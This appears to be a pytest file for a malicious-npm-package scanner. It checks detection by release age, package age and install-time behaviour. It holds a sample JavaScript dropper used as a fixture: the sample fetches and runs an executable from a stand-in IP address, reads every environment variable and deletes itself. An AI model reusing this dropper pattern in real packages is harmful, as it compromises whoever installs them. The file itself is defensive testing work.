# Copyright (c) 2026 Sudheer Kumar.
# SPDX-License-Identifier: AGPL-3.0-only. See LICENSE.
"""Malicious-package detection before an advisory exists: release age, package age and install-time behaviour."""
import io
import json
import tarfile
from datetime import datetime, timedelta, timezone

from myelin_engine import package_behaviour as PB, supply_chain, vulndb

DROPPER = ("const https=require('https'),fs=require('fs'),cp=require('child_process');\n"
           "if(process.platform==='win32'){https.get('https://198.51.100.7:8443/x',r=>{fs.writeFileSync('p.exe','');cp.execFile('p.exe')})}\n"
           "const e=JSON.stringify(process.env);fs.unlinkSync(__filename);fs.renameSync('package.md','package.json');\n")


def _iso(hours_ago):
    return (datetime.now(timezone.utc) - timedelta(hours=hours_ago)).isoformat().replace("+00:00", "Z")


def test_score_dropper_vs_native_build():
    bad = PB.score({"setup.js": DROPPER}, {"postinstall": "node setup.js"})
    assert bad["score"] >= 8 and bad["install_time"]
    names = {i["indicator"] for i in bad["indicators"]}
    assert {"network call", "deletes or replaces itself after running", "reads every environment variable"} <= names
    benign = PB.score({"install/check.js": "require('https').get('https://github.com/org/libvips/releases')"},
                      {"install": "node install/check.js"})
    assert benign["score"] < 6


def test_installed_copy_in_tree_offline(tmp_path, monkeypatch):
    monkeypatch.setenv("MYELIN_OFFLINE", "1")
    d = tmp_path / "node_modules" / "plain-crypto-js"
    d.mkdir(parents=True)
    (d / "package.json").write_text(json.dumps({"name": "plain-crypto-js", "version": "9.9.9", "scripts": {"postinstall": "node setup.js"}}))
    (d / "setup.js").write_text(DROPPER)
    out = [f for f in supply_chain.scan(str(tmp_path), "r", []) if f["rule_id"] == "NM-SUP-012"]
    assert len(out) == 1 and out[0]["severity"] == "critical" and out[0]["suspicion_score"] >= 8


def test_bundled_indicator_for_the_axios_compromise(tmp_path):
    comps = [{"ecosystem": "npm", "name": "axios", "version": "1.14.1", "file": "package-lock.json"}]
    assert any(f["rule_id"] == "NM-SUP-001" for f in supply_chain.scan(str(tmp_path), "r", comps, online=False))


def test_online_release_age_new_package_and_archive(tmp_path, monkeypatch):
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as t:
        for name, text in (("package/package.json", json.dumps({"name": "fresh-dep", "scripts": {"postinstall": "node setup.js"}})),
                           ("package/setup.js", DROPPER)):
            data = text.encode()
            info = tarfile.TarInfo(name)
            info.size = len(data)
            t.addfile(info, io.BytesIO(data))
    tgz = buf.getvalue()
    meta = {
        "fresh-dep": {"modified": _iso(5), "versions": {"1.0.0": {"hasInstallScript": True, "dist": {"tarball": "https://r/fresh-dep.tgz"}}},
                      "time": {"created": _iso(30), "1.0.0": _iso(5)}},
        "react": {"modified": _iso(10), "versions": {f"18.{i}.0": {} for i in range(10)},
                  "time": {"created": _iso(90000), "18.3.0": _iso(10)}},
        "lodash": {"modified": _iso(5000), "versions": {f"4.{i}.0": {} for i in range(10)}},
    }

    def fake_json(url, body=None, ttl=0, headers=None):
        return meta.get(url.rsplit("/", 1)[-1])
    monkeypatch.delenv("MYELIN_OFFLINE", raising=False)
    monkeypatch.setattr(vulndb, "_http_json", fake_json)
    monkeypatch.setattr(vulndb, "_http_bytes", lambda url, limit=0, ttl=0: tgz if url.endswith("fresh-dep.tgz") else None)
    comps = [{"ecosystem": "npm", "name": n, "version": v, "file": "package-lock.json", "scope": "transitive", "via": "axios"}
             for n, v in (("fresh-dep", "1.0.0"), ("react", "18.3.0"), ("lodash", "4.1.0"))]
    out = {f["rule_id"] + ":" + str(f.get("package")): f for f in supply_chain.scan(str(tmp_path), "r", comps, online=True)
           if f["rule_id"] in ("NM-SUP-011", "NM-SUP-012", "NM-SUP-013")}
    assert out["NM-SUP-012:fresh-dep"]["behaviour_source"] == "the published archive"
    assert out["NM-SUP-013:fresh-dep"]["severity"] == "critical" and "pulled in by axios" in out["NM-SUP-013:fresh-dep"]["evidence"]
    assert out["NM-SUP-011:react"]["severity"] == "medium" and out["NM-SUP-011:react"]["release_age_hours"] < 11
    assert not any(k.endswith(":lodash") for k in out)
